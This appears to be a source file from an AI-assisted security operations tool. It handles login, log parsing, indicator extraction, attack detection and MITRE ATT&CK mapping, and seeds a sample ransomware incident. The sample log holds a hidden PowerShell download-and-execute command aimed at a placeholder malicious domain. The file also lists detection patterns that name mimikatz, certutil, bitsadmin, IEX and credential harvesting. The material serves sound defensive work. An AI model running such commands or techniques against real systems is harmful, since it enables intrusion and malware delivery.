/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import { Router, Request, Response, NextFunction } from "express";
import { config } from "./config";
import { logger } from "./logger";
import { IncidentState, IOCEntry, MITREMapping, AttackStage } from "../agents/state";
import { queryAIEngine } from "./ai_engine";
import { orchestrateThreatEnrichment } from "./threat_intel";
import jwt from "jsonwebtoken";
import bcrypt from "bcryptjs";
import { pool, query as dbQuery, initDatabase } from "./database";

export const apiRouter = Router();

// --- HYBRID DATABASE STORE (PostgreSQL with In-Memory Fallback) ---
const USE_DATABASE = !!config.DATABASE_URL;
let dbInitialized = false;

if (USE_DATABASE) {
  initDatabase().then(() => {
    dbInitialized = true;
    logger.info("API_ROUTER", "Database persistence layer activated");
  }).catch(() => {
    logger.warn("API_ROUTER", "Database unavailable, using in-memory store");
  });
}

// In-memory stores (used as fallback or primary if no DATABASE_URL)
const incidentsStore: Map<string, IncidentState> = new Map();
const usersStore: Map<string, { username: string; email: string; passwordHash: string; role: string; joinedAt: string }> = new Map();
const logsStore: Map<string, any[]> = new Map();
const chatHistoryStore: Map<string, any[]> = new Map();

function escapeHtml(value: unknown): string {
  return String(value ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

// --- HELPER TO INITIALIZE AN EMPTY INCIDENT ---
const createEmptyIncident = (id: string, title: string, rawLogs: string, autoMode?: boolean): IncidentState => ({
  id,
  title,
  description: "Advanced cognitive security incident investigation.",
  rawLogs,
  status: "new",
  currentAgent: "Supervisor",
  autoMode: autoMode || false,
  logsAnalyzed: 1,
  riskScore: 30,
  confidenceScore: 85,
  iocs: [],
  mitreMappings: [],
  hypotheses: [],
  timeline: [],
  approvalsRequired: [],
  approvalsGranted: {},
  auditTrail: [
    {
      timestamp: new Date().toISOString(),
      agent: "System",
      action: "INITIALIZE",
      details: `Incident record ${id} successfully initialized in SOC Copilot.${autoMode ? ' Auto-execution mode enabled.' : ''}`,
    },
  ],
});

// --- JWT AUTHENTICATION MIDDLEWARE ---
export interface AuthenticatedRequest extends Request {
  user?: {
    username: string;
    role: string;
  };
}

export function authenticateToken(req: AuthenticatedRequest, res: Response, next: NextFunction) {
  const authHeader = req.headers["authorization"];
  const token = authHeader && authHeader.split(" ")[1];

  if (!token) {
    return res.status(401).json({ error: "Access denied. Token missing." });
  }

  try {
    const verified = jwt.verify(token, config.JWT_SECRET) as { username: string; role: string };
    req.user = verified;
    next();
  } catch (err) {
    return res.status(403).json({ error: "Invalid token or expired session." });
  }
}

// --- SECURE RATE LIMITER MIDDLEWARE ---
const clientRequestCounts = new Map<string, { count: number; resetAt: number }>();
export function rateLimiter(req: Request, res: Response, next: NextFunction) {
  const ip = req.ip || "unknown";
  const now = Date.now();
  const limitWindow = config.RATE_LIMIT_WINDOW_MS;
  const maxRequests = config.RATE_LIMIT_MAX;

  const rateData = clientRequestCounts.get(ip);

  if (!rateData || now > rateData.resetAt) {
    clientRequestCounts.set(ip, { count: 1, resetAt: now + limitWindow });
    return next();
  }

  rateData.count += 1;
  if (rateData.count > maxRequests) {
    logger.security("API_SECURITY", `Rate Limit Exceeded for IP: ${ip}`, "AUDIT_RATE_LIMIT", { ip });
    return res.status(429).json({
      error: "Too Many Requests",
      message: "Rate limit exceeded. Please try again later.",
    });
  }

  next();
}

// Strict rate limiter for authentication endpoints (20 attempts per 15 min per IP)
const authRequestCounts = new Map<string, { count: number; resetAt: number }>();
export function authRateLimiter(req: Request, res: Response, next: NextFunction) {
  const ip = req.ip || "unknown";
  const now = Date.now();
  const limitWindow = 15 * 60 * 1000;
  const maxRequests = 20;

  const rateData = authRequestCounts.get(ip);
  if (!rateData || now > rateData.resetAt) {
    authRequestCounts.set(ip, { count: 1, resetAt: now + limitWindow });
    return next();
  }

  rateData.count += 1;
  if (rateData.count > maxRequests) {
    logger.security("AUTH_SECURITY", `Auth Rate Limit Exceeded for IP: ${ip}`, "AUDIT_AUTH_RATE_LIMIT", { ip });
    return res.status(429).json({
      error: "Too Many Requests",
      message: "Too many authentication attempts. Please try again later.",
    });
  }

  next();
}

// --- AUTOMATIC LOG PARSING ENGINE ---
function parseAndNormalizeLogs(rawText: string): any[] {
  const lines = rawText.split("\n").filter((l) => l.trim().length > 0);
  const parsedLogs: any[] = [];

  for (const line of lines) {
    let timestamp = new Date().toISOString();
    let sourceIp = "";
    let destIp = "";
    let username = "system";
    let eventType = "General Log Event";
    let severity: "LOW" | "MEDIUM" | "HIGH" | "CRITICAL" = "LOW";
    let processName = "";
    let url = "";
    let domain = "";

    // Regex matches
    const ipMatches = line.match(/\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b/g) || [];
    if (ipMatches.length > 0) sourceIp = ipMatches[0] ?? "";
    if (ipMatches.length > 1) destIp = ipMatches[1] ?? "";

    const urlMatch = line.match(/https?:\/\/(?:www\.)?[-a-zA-Z0-9@:%._\+~#=]{1,256}\.[a-zA-Z0-9()]{1,6}\b(?:[-a-zA-Z0-9()@:%_\+.~#?&//=]*)/i);
    if (urlMatch) {
      url = urlMatch[0];
      try {
        const u = new URL(url);
        domain = u.hostname;
      } catch {
        // Fallback split
        domain = url.split("/")[2] || "";
      }
    }

    // Windows Event Logs parsing
    if (line.includes("EventID=")) {
      const eventIdMatch = line.match(/EventID=(\d+)/);
      const id = eventIdMatch ? eventIdMatch[1] : "";
      eventType = `Windows Security Event ID ${id}`;
      
      if (id === "4625") {
        eventType = "Failed User Logon (4625)";
        severity = "HIGH";
        username = line.match(/TargetUserName="([^"]+)"/) ? line.match(/TargetUserName="([^"]+)"/)?.[1] || "unknown" : "unknown";
      } else if (id === "4624") {
        eventType = "Successful User Logon (4624)";
        severity = "LOW";
      } else if (id === "4672") {
        eventType = "Special Privilege Logon (4672)";
        severity = "HIGH";
      } else if (id === "1" || line.includes("ProcessCreate")) {
        eventType = "Process Creation (Sysmon 1)";
        severity = "MEDIUM";
        const imgMatch = line.match(/Image="([^"]+)"/) || line.match(/Image=([^ ]+)/);
        processName = imgMatch ? imgMatch[1].replace(/"/g, "") : "";
      }
    } 
    // Linux / Sudo Syslog parsing
    else if (line.includes("sudo:") || line.includes("sshd")) {
      eventType = line.includes("sudo:") ? "Sudo Command Execution" : "SSH Session Event";
      severity = line.includes("Failed") || line.includes("failure") ? "HIGH" : "MEDIUM";
      const userMatch = line.match(/user\s+([^ ]+)/i) || line.match(/for\s+([^ ]+)/i);
      username = userMatch ? userMatch[1] : "root";
    }
    // Web Server Logs parsing
    else if (line.includes("GET") || line.includes("POST")) {
      eventType = "HTTP Web Request";
      severity = line.includes("UNION") || line.includes("<script>") || line.includes("../") ? "CRITICAL" : "LOW";
      
      const pathMatch = line.match(/"(GET|POST|PUT|DELETE)\s+([^\s]+)\s+HTTP/);
      if (pathMatch) {
        url = pathMatch[2];
      }
    }

    parsedLogs.push({
      timestamp,
      sourceIp,
      destIp,
      username,
      eventType,
      severity,
      processName,
      url,
      domain,
      raw: line,
    });
  }

  return parsedLogs;
}

// --- REGEX IOC EXTRACTION ---
export function extractIOCs(rawText: string): { type: IOCEntry["type"]; value: string }[] {
  const iocs: { type: IOCEntry["type"]; value: string }[] = [];

  // 1. IP Addresses (excluding local loopbacks & typical subnets)
  const ips = rawText.match(/\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b/g) || [];
  for (const ip of ips) {
    if (!ip.startsWith("127.") && !ip.startsWith("192.168.") && !ip.startsWith("10.") && ip !== "0.0.0.0" && ip !== "255.255.255.255") {
      iocs.push({ type: "IP", value: ip });
    }
  }

  // 2. MD5 / SHA256 Hashes
  const sha256s = rawText.match(/\b[a-fA-F0-9]{64}\b/g) || [];
  for (const sha of sha256s) {
    iocs.push({ type: "Hash", value: sha });
  }
  const md5s = rawText.match(/\b[a-fA-F0-9]{32}\b/g) || [];
  for (const md5 of md5s) {
    iocs.push({ type: "Hash", value: md5 });
  }

  // 3. URLs
  const urlRegex = /https?:\/\/(?:www\.)?[-a-zA-Z0-9@:%._\+~#=]{1,256}\.[a-zA-Z0-9()]{1,6}\b(?:[-a-zA-Z0-9()@:%_\+.~#?&//=]*)/gi;
  const urls = rawText.match(urlRegex) || [];
  for (const u of urls) {
    iocs.push({ type: "URL", value: u });
  }

  // 4. Domains (extracted from URLs or parsed host names)
  urls.forEach((urlStr) => {
    try {
      const parsedUrl = new URL(urlStr);
      if (parsedUrl.hostname && parsedUrl.hostname !== "localhost") {
        iocs.push({ type: "Domain", value: parsedUrl.hostname });
      }
    } catch {
      // Ignored
    }
  });

  // 5. Domains (standalone — only in the host.txt / .com/.net/.org style TLDs,
  //    avoiding false-positives from filenames like powershell.exe)
  const standaloneDomainRe = /\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+(?:com|net|org|edu|gov|mil|io|co|uk|de|fr|ru|cn|in|xyz|info|biz|me|tv|ai|dev|app|online|site|tech|store|cloud|host)\b/gi;
  const standaloneDomains = rawText.match(standaloneDomainRe) || [];
  for (const domain of standaloneDomains) {
    // Skip if this domain is already captured as part of a URL
    const cleaned = domain.toLowerCase();
    const isSubstringOfUrl = urls.some((u) => u.toLowerCase().includes(cleaned));
    if (isSubstringOfUrl) continue;

    // Skip CamelCase namespace/class references like System.Net, System.IO,
    // Microsoft.Win32, etc. (real domains are typically lowercase labels)
    const segments = domain.split(".");
    if (segments.some((seg: string) => seg.length > 0 && seg[0] === seg[0].toUpperCase() && seg[0] !== seg[0].toLowerCase())) continue;

    if (cleaned.startsWith("www.")) iocs.push({ type: "Domain", value: cleaned.slice(4) });
    else iocs.push({ type: "Domain", value: cleaned });
  }

  // 6. Suspicious Process / File names (executables, scripts, DLLs)
  const processRe = /\b[a-zA-Z0-9_\-]{1,60}\.(?:exe|bat|ps1|vbs|js|jse|wsf|scr|pif|com|dll|jar|hta|lnk|reg|cpl|msi|sys)\b/gi;
  const processMatches = rawText.match(processRe) || [];

  // Collect URL hostnames so we don't flag them as processes (e.g. evil-server.com in a URL)
  const urlHostnames: string[] = [];
  for (const u of urls) {
    try {
      const h = new URL(u).hostname;
      if (h) urlHostnames.push(h.toLowerCase());
    } catch { /* Ignored */ }
  }

  for (const proc of processMatches) {
    const procLower = proc.toLowerCase();
    // Skip only if this is actually the URL hostname (payload.exe path elements are still valid processes)
    if (urlHostnames.some((h) => procLower === h || procLower.endsWith(`.${h}`))) continue;
    iocs.push({ type: "Process", value: procLower });
  }

  // 7. Suspicious Commands & Batch signatures commonly used by malware / attackers
  const commandSignatures: { pattern: RegExp; label: (m: string) => string }[] = [
    { pattern: /netsh\s+wlan\s+show\s+(?:profile|profiles)[^\n\r]*/gi, label: (m) => `Wi-Fi Credential Harvesting: ${m.trim()}` },
    { pattern: /powershell(?:\.exe)?[\s\S]{0,200}?-?c(?:ommand)?[^\n\r]*/gi, label: (m) => `PowerShell Command Invocation: ${m.trim().slice(0, 200)}` },
    { pattern: /Invoke-Expression[^\n\r]*/gi, label: (m) => `PowerShell Expression Invocation: ${m.trim().slice(0, 200)}` },
    { pattern: /DownloadFile[^\n\r]*/gi, label: (m) => `File Download Primitive: ${m.trim().slice(0, 200)}` },
    { pattern: /IEX\s*\([^\n\r]*/gi, label: (m) => `Inline PowerShell Execution (IEX): ${m.trim().slice(0, 200)}` },
    { pattern: /mimikatz[^\n\r]*/gi, label: (m) => `Credential-Dumping Utility: ${m.trim().slice(0, 200)}` },
    { pattern: /schtasks\s+\/create[^\n\r]*/gi, label: (m) => `Persistence via Scheduled Task: ${m.trim().slice(0, 200)}` },
    { pattern: /reg\s+add[^\n\r]*(?:run|startup)[^\n\r]*/gi, label: (m) => `Persistence via Registry Run Key: ${m.trim().slice(0, 200)}` },
    { pattern: /certutil\s+-urlcache[^\n\r]*/gi, label: (m) => `Web Download via certutil: ${m.trim().slice(0, 200)}` },
    { pattern: /bitsadmin[^\n\r]*(?:transfer|\/download)[^\n\r]*/gi, label: (m) => `File Transfer via BITSAdmin: ${m.trim().slice(0, 200)}` },
    { pattern: /\bk\w*:\s*(?:echo\s+)?[^\n\r]*(?:key content|key=clear)[^\n\r]*/gi, label: (m) => `Plaintext Key Disclosure: ${m.trim().slice(0, 200)}` },
    { pattern: /wget[^\n\r]*|curl[^\n\r]*(?:-o|--output| -k )[^\n\r]*/gi, label: (m) => `Remote Payload Retrieval: ${m.trim().slice(0, 200)}` },
    { pattern: /whoami\s*\/all[^\n\r]*/gi, label: (m) => `Post-Exploitation Recon (whoami /all): ${m.trim().slice(0, 200)}` },
    { pattern: /rundll32[^\n\r]*/gi, label: (m) => `Rundll32 Execution: ${m.trim().slice(0, 200)}` },
    { pattern: /(?:cmd|cmd\.exe)\s+\/c[^\n\r]*/gi, label: (m) => `Command Shell Invocation: ${m.trim().slice(0, 200)}` },
  ];
  for (const sig of commandSignatures) {
    const matches = rawText.match(sig.pattern) || [];
    for (const m of matches) {
      iocs.push({ type: "Command", value: sig.label(m) });
    }
  }

  // 8. Deduplicate (case-insensitive for Process/Domain types)
  const seen = new Set<string>();
  return iocs.filter((ioc) => {
    const key = `${ioc.type}:${ioc.value}`;
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
}

// --- ATTACK DETECTION ENGINE & MITRE ATT&CK MAPPING ---
export function runAttackDetectionAndMITRE(parsedLogs: any[]): { alerts: any[]; mappings: MITREMapping[] } {
  const alerts: any[] = [];
  const mappings: MITREMapping[] = [];

  const addMapping = (tactic: string, technique: string, evidence: string, confidence: number) => {
    const key = `${tactic}:${technique}`;
    if (mappings.some((m) => `${m.tactic}:${m.technique}` === key)) {
      return;
    }
    mappings.push({ tactic, technique, evidence, confidence });
  };

  const sqlInjectionPattern = /UNION\s+SELECT|SELECT.*FROM|INSERT\s+INTO|OR\s+1\s*=\s*1|--/i;
  const xssPattern = /<script>|alert\(|javascript:|onerror=/i;
  const pathTraversalPattern = /\.\.\/\.\.\/|etc\/passwd|boot\.ini/i;
  const powershellExecutionPattern = /(powershell(?:\.exe)?|Invoke-WebRequest|DownloadFile|curl|wget|IEX\s*\(|Start-Process)/i;

  let failedLogonsCount = 0;
  const failedLogonIPs = new Set<string>();

  for (const log of parsedLogs) {
    const raw = String(log.raw ?? "");

    // 1. SQL Injection Detection
    if (sqlInjectionPattern.test(raw)) {
      alerts.push({
        type: "SQL Injection Payload Detected",
        severity: "CRITICAL",
        description: `Potential SQL injection attempt targeting database endpoints via string parsing.`,
        evidence: raw,
      });
      addMapping("Initial Access", "T1190 - Exploit Public-Facing Application", `SQL Injection payload found in HTTP request: ${raw}`, 95);
    }

    // 2. XSS Scripting Detection
    if (xssPattern.test(raw)) {
      alerts.push({
        type: "Cross Site Scripting Attempt",
        severity: "HIGH",
        description: "Script injection pattern identified inside incoming request headers or URLs.",
        evidence: raw,
      });
      addMapping("Execution", "T1203 - Exploitation for Client Execution", `XSS scripting tags found: ${raw}`, 90);
    }

    // 3. Path Traversal
    if (pathTraversalPattern.test(raw)) {
      alerts.push({
        type: "Directory Path Traversal Attempt",
        severity: "HIGH",
        description: "Relative file paths referencing system keys or root directories.",
        evidence: raw,
      });
    }

    // 4. Failed Logon Accumulator
    if (log.eventType?.includes("Failed User Logon") || raw.includes("Failed password")) {
      failedLogonsCount++;
      if (log.sourceIp) failedLogonIPs.add(log.sourceIp);
    }

    // 5. Privilege Escalation
    if (raw.includes("sudo:") && (raw.includes("root") || raw.includes("administrator"))) {
      alerts.push({
        type: "Suspicious Privilege Escalation",
        severity: "HIGH",
        description: "Execution of elevated command line binaries targeting administrative contexts.",
        evidence: raw,
      });
      addMapping("Privilege Escalation", "T1078 - Valid Accounts", `Elevated sudo authentication trigger: ${raw}`, 85);
    }

    const processName = String(log.processName ?? "");
    const isPowerShellExecution =
      processName.toLowerCase().includes("powershell") ||
      powershellExecutionPattern.test(raw) ||
      raw.toLowerCase().includes("downloadfile") ||
      raw.toLowerCase().includes("invoke-webrequest");

    // 6. Malware Executables / PowerShell payload staging
    if (isPowerShellExecution) {
      alerts.push({
        type: "Malicious File Download Trigger",
        severity: "CRITICAL",
        description: `PowerShell or script interpreter executing an outbound payload download and execution routine.`,
        evidence: raw,
      });
      addMapping("Execution", "T1059.001 - PowerShell", `PowerShell execution chain downloaded and launched a payload: ${raw}`, 96);
      addMapping("Command and Control", "T1105 - Ingress Tool Transfer", `PowerShell or curl download and execute routine: ${raw}`, 95);
    }
  }

  // Check Brute Force Heuristics
  if (failedLogonsCount >= 3 || (failedLogonsCount >= 1 && failedLogonIPs.size >= 1 && /administrator|root/i.test(JSON.stringify(parsedLogs)))) {
    alerts.push({
      type: "Credential Brute Force",
      severity: "CRITICAL",
      description: `Detected ${failedLogonsCount} failed authentication attempts originating from ${failedLogonIPs.size || 1} hosts.`,
      evidence: `Failed logon events total count: ${failedLogonsCount}`,
    });
    addMapping("Credential Access", "T1110 - Brute Force", `Identified persistent login brute force patterns.`, 90);
  }

  return { alerts, mappings };
}

// --- COGNITIVE RISK SCORING ENGINE ---
function calculateRiskScore(severity: string, iocs: IOCEntry[], detectionsCount: number): number {
  let score = 20;

  if (severity === "CRITICAL") score += 35;
  else if (severity === "HIGH") score += 25;
  else if (severity === "MEDIUM") score += 15;

  // Add 10 points for each malicious IOC found, capped at 30
  const maliciousCount = iocs.filter((i) => i.reputation === "malicious").length;
  score += Math.min(maliciousCount * 10, 30);

  // Add points for attack detections
  score += Math.min(detectionsCount * 12, 25);

  return Math.min(Math.max(score, 5), 100);
}

// Seed Initial Incident State properly
const seedId = "INC-2026-8841";
const seedRawLogs = `2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"`;

const parsedSeedLogs = parseAndNormalizeLogs(seedRawLogs);
const seedIOCs = [
  {
    type: "Domain" as const,
    value: "malicious-domain.com",
    source: "VirusTotal v3",
    reputation: "malicious" as const,
    findings: "Flagged C2 Server hostname connected with dynamic DNS providers."
  },
  {
    type: "URL" as const,
    value: "http://malicious-domain.com/payload.exe",
    source: "VirusTotal / URLScan.io",
    reputation: "malicious" as const,
    findings: "Infectious dropper executable hosting active agent malware payload."
  },
  {
    type: "IP" as const,
    value: "185.220.101.5",
    source: "AbuseIPDB Enterprise Feed",
    reputation: "malicious" as const,
    findings: "Tor Exit Node actively engaging in credential harvesting and server port scans."
  }
];

const seedIncident = createEmptyIncident(seedId, "Ransomware Delivery & Brute Force on Domain Controller DC-01", seedRawLogs);
seedIncident.status = "investigating";
seedIncident.currentAgent = "Investigation Agent";
seedIncident.logsAnalyzed = parsedSeedLogs.length;
seedIncident.iocs = seedIOCs;
seedIncident.riskScore = 95;
seedIncident.triageDetails = {
  severity: "CRITICAL",
  deduplicated: true,
  isFalsePositive: false,
  businessImpact: "Active infection threat on domain infrastructure assets. Threat actors can pivot laterally.",
  assetCriticality: "Critical (Core Domain Services)",
  reasoning: "PowerShell download coupled with Tor IP failed logins represents high-priority active cyber intrusion.",
};
seedIncident.timeline = [
  {
    timestamp: "2026-07-19T08:30:12.000Z",
    event: "Outbound PowerShell Web Request",
    severity: "HIGH",
    source: "Sysmon EventID 1",
    details: "Process powershell.exe instantiated to request 'http://malicious-domain.com/payload.exe'.",
  },
  {
    timestamp: "2026-07-19T08:30:45.000Z",
    event: "Binary Written to Public Space",
    severity: "CRITICAL",
    source: "Sysmon EventID 11",
    details: "Target payload binary 'C:\\Users\\Public\\payload.exe' successfully written to local disk space.",
  },
  {
    timestamp: "2026-07-19T08:31:05.000Z",
    event: "Tor Failed Logon Attempt",
    severity: "HIGH",
    source: "Security EventID 4625",
    details: "Failed logon attempt for 'administrator' from verified malicious Tor exit node 185.220.101.5.",
  }
];
seedIncident.mitreMappings = [
  {
    tactic: "Execution",
    technique: "T1059.001 - PowerShell Command",
    evidence: "Sysmon log showing execution of powershell.exe script downloads.",
    confidence: 95
  },
  {
    tactic: "Command and Control",
    technique: "T1105 - Ingress Tool Transfer",
    evidence: "Outbound network connection downloading executable file from host.",
    confidence: 90
  }
];
seedIncident.hypotheses = [
  {
    statement: "Active lateral pivot is in progress via privilege harvesting.",
    status: "active",
    evidence: ["Administrator login failures from outside network scope."],
    reasoning: "Attackers are hunting active user session credentials to bypass localized controls."
  }
];

incidentsStore.set(seedId, seedIncident);
logsStore.set(seedId, parsedSeedLogs);
chatHistoryStore.set(seedId, [
  {
    role: "assistant",
    content: "Welcome to the SOC Copilot Security Chat Room. I have loaded security logs from **INC-2026-8841**. Ask me to analyze or explain this attack!"
  }
]);

// --- SECURITY LOGS MIDDLEWARE ---
apiRouter.use((req: Request, res: Response, next: NextFunction) => {
  const start = Date.now();
  res.on("finish", () => {
    const duration = Date.now() - start;
    logger.info("API_ROUTER", `${req.method} ${req.originalUrl} | Status: ${res.statusCode} | Duration: ${duration}ms`);
  });
  next();
});

// --- API ENDPOINTS ---

// 1. Authentication Endpoints
apiRouter.post("/auth/register", authRateLimiter, async (req: Request, res: Response) => {
  const rawUsername = typeof req.body?.username === "string" ? req.body.username.trim() : "";
  const rawEmail = typeof req.body?.email === "string" ? req.body.email.trim().toLowerCase() : "";
  const password = typeof req.body?.password === "string" ? req.body.password : "";

  if (!rawUsername || !rawEmail || !password) {
    return res.status(400).json({ error: "Missing registration fields (username, email, password)" });
  }

  if (!/^[a-zA-Z0-9_-]{3,32}$/.test(rawUsername)) {
    return res.status(400).json({ error: "Username must be 3-32 characters (letters, numbers, _ or -)." });
  }

  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(rawEmail) || rawEmail.length > 100) {
    return res.status(400).json({ error: "Invalid email address." });
  }

  if (password.length < 8 || password.length > 128) {
    return res.status(400).json({ error: "Password must be between 8 and 128 characters." });
  }

  const normalizedKey = rawUsername.toLowerCase();
  for (const existing of usersStore.values()) {
    if (existing.username.toLowerCase() === normalizedKey) {
      return res.status(409).json({ error: "Username already exists." });
    }
    if (existing.email === rawEmail) {
      return res.status(409).json({ error: "Email already registered." });
    }
  }

  const passwordHash = await bcrypt.hash(password, 12);
  const newUser = {
    username: rawUsername,
    email: rawEmail,
    role: "SOC Analyst Tier 1",
    joinedAt: new Date().toISOString()
  };

  usersStore.set(rawUsername, { ...newUser, passwordHash });
  logger.info("AUTH_SECURITY", `Registered new user profile: ${rawUsername}`);
  
  const token = jwt.sign(
    { username: newUser.username, role: newUser.role },
    config.JWT_SECRET,
    { expiresIn: config.JWT_EXPIRES_IN as any }
  );
  res.status(201).json({ user: newUser, token });
});

apiRouter.post("/auth/login", authRateLimiter, async (req: Request, res: Response) => {
  const username = typeof req.body?.username === "string" ? req.body.username.trim() : "";
  const password = typeof req.body?.password === "string" ? req.body.password : "";
  if (!username || !password) {
    return res.status(400).json({ error: "Missing login parameters." });
  }

  const user = usersStore.get(username);
  if (!user) {
    return res.status(401).json({ error: "Invalid username or password." });
  }

  const passwordValid = await bcrypt.compare(password, user.passwordHash);
  if (!passwordValid) {
    return res.status(401).json({ error: "Invalid username or password." });
  }

  const token = jwt.sign(
    { username: user.username, role: user.role },
    config.JWT_SECRET,
    { expiresIn: config.JWT_EXPIRES_IN as any }
  );
  res.json({
    user: {
      username: user.username,
      email: user.email,
      role: user.role,
      joinedAt: user.joinedAt
    },
    token
  });
});

apiRouter.get("/auth/profile", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  if (!req.user) return res.status(401).json({ error: "Unauthorized" });
  const user = usersStore.get(req.user.username);
  if (!user) return res.status(404).json({ error: "User not found" });

  res.json({
    username: user.username,
    email: user.email,
    role: user.role,
    joinedAt: user.joinedAt
  });
});

// 2. Health & Status
apiRouter.get("/health", (req: Request, res: Response) => {
  res.json({
    status: "ok",
    timestamp: new Date().toISOString(),
    environment: config.NODE_ENV,
    api_version: "1.0.0",
    gemini_connected: !!config.GEMINI_API_KEY,
    grok_connected: !!config.GROK_API_KEY,
  });
});

// 3. Get All Incidents
apiRouter.get("/incidents", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  res.json(Array.from(incidentsStore.values()));
});

// 4. Get Incident by ID
apiRouter.get("/incidents/:id", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident record not found" });
  }
  res.json(incident);
});

// 5. Get Detailed Parsed Log Events for Incident
apiRouter.get("/incidents/:id/logs", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const logs = logsStore.get(req.params.id) || [];
  res.json(logs);
});

// 6. Log Upload & Parsing Engine (Create New Incident)
apiRouter.post("/incidents", authenticateToken, async (req: AuthenticatedRequest, res: Response) => {
  const title = typeof req.body?.title === "string" ? req.body.title.trim() : "";
  const rawLogs = typeof req.body?.rawLogs === "string" ? req.body.rawLogs : "";
  const autoMode = req.body?.autoMode === true;
  if (!title || !rawLogs.trim()) {
    return res.status(400).json({ error: "Missing title or raw logs to perform parsing." });
  }
  if (title.length > 200) {
    return res.status(400).json({ error: "Incident title must be 200 characters or fewer." });
  }

  const id = `INC-${new Date().getFullYear()}-${Math.floor(1000 + Math.random() * 9000)}`;
  
  try {
    // 1. Initial State Record
    const incident = createEmptyIncident(id, title, rawTextNormalize(rawLogs), autoMode === true);
    
    // 2. Parse logs into normalized schema
    const parsedLogs = parseAndNormalizeLogs(rawLogs);
    logsStore.set(id, parsedLogs);
    incident.logsAnalyzed = parsedLogs.length;

    // 3. Extract IOCs
    const extracted = extractIOCs(rawLogs);
    
    // 4. Enrich IOCs via automated threat feeds
    const enrichedIocs: IOCEntry[] = await Promise.all(
      extracted.map(async (ioc) => {
        try {
          return await orchestrateThreatEnrichment(ioc.type, ioc.value);
        } catch (err: any) {
          return {
            type: ioc.type,
            value: ioc.value,
            source: "Threat Intelligence Simulator (Fallback)",
            reputation: "unknown",
            findings: `Passive reputation scan timed out: ${err.message}`
          };
        }
      })
    );
    incident.iocs = enrichedIocs;

    // 5. Detect Attacks and Map to MITRE
    const { alerts, mappings } = runAttackDetectionAndMITRE(parsedLogs);
    incident.mitreMappings = mappings;

    // 6. Calculate Dynamic Risk Score
    const maxAlertSeverity = alerts.reduce((max, alert) => {
      const ranks = { LOW: 1, MEDIUM: 2, HIGH: 3, CRITICAL: 4 };
      return ranks[alert.severity as keyof typeof ranks] > ranks[max as keyof typeof ranks] ? alert.severity : max;
    }, "LOW");
    
    incident.riskScore = calculateRiskScore(maxAlertSeverity, enrichedIocs, alerts.length);

    // 7. Initial Triage Details
    incident.triageDetails = {
      severity: maxAlertSeverity as any,
      deduplicated: true,
      isFalsePositive: false,
      businessImpact: `Automatic analysis identified ${alerts.length} distinct attack indicators. Risk assessment ongoing.`,
      assetCriticality: "Medium",
      reasoning: `Extracted ${enrichedIocs.length} C2 IPs/domains. Registered malicious indicators linked to brute force or remote command scripts.`
    };

    // 8. Generate Timeline Events Chronologically
    incident.timeline = parsedLogs
      .filter((l) => l.severity !== "LOW" || l.eventType.includes("Logon"))
      .map((l) => ({
        timestamp: l.timestamp,
        event: l.eventType,
        severity: l.severity,
        source: l.processName || "Security Log Engine",
        details: l.raw.length > 120 ? l.raw.slice(0, 120) + "..." : l.raw
      }))
      .slice(0, 10); // Keep top 10

    // Initialize blank chat thread
    chatHistoryStore.set(id, [
      {
        role: "assistant",
        content: `Greetings! I am your interactive AI SOC Analyst Copilot. I have parsed logs for **${id}** and identified **${alerts.length} alerts** with an aggregate risk score of **${incident.riskScore}/100**. Ask me to investigate further!`
      }
    ]);

    incidentsStore.set(id, incident);
    logger.info("API_ROUTER", `Successfully parsed and triaged uploaded incident logs: ${id}`);
    res.status(201).json(incident);

  } catch (err: any) {
    logger.error("API_ROUTER", `Failure inside log parsing engine: ${err.message}`);
    res.status(500).json({ error: "Failed to parse and initialize incident logs", message: err.message });
  }
});

// Helper normalization
function rawTextNormalize(text: string): string {
  return text.replace(/\r\n/g, "\n");
}

function buildLocalChatResponse(incident: IncidentState, message: string): string {
  const mappings = Array.isArray(incident.mitreMappings) ? incident.mitreMappings : [];
  const maliciousIocs = (incident.iocs || []).filter((ioc) => ioc.reputation === "malicious");
  const timeline = Array.isArray(incident.timeline) ? incident.timeline : [];
  const question = message.toLowerCase();
  const techniques = mappings.length > 0
    ? mappings.map((mapping) => `${mapping.technique} (${mapping.tactic}, confidence ${mapping.confidence}%)`).join("; ")
    : "No ATT&CK techniques were mapped yet.";
  const indicators = maliciousIocs.length > 0
    ? maliciousIocs.map((ioc) => `${ioc.type}: ${ioc.value}`).join(", ")
    : "No malicious reputation matches are currently recorded.";
  const latestEvents = timeline.slice(-3).map((event) => `${event.timestamp} ${event.event}`).join("; ");

  if (question.includes("mitre") || question.includes("attack technique") || question.includes("technique")) {
    return [
      `## MITRE ATT&CK findings for ${incident.id}`,
      `Risk score: ${incident.riskScore}/100 | Severity: ${incident.triageDetails?.severity || "UNKNOWN"}`,
      "",
      `Mapped techniques: ${techniques}`,
      mappings.length > 0
        ? "These mappings are based on the uploaded telemetry and the evidence recorded for this incident."
        : "No valid ATT&CK mapping is currently available for the uploaded telemetry.",
    ].join("\n");
  }

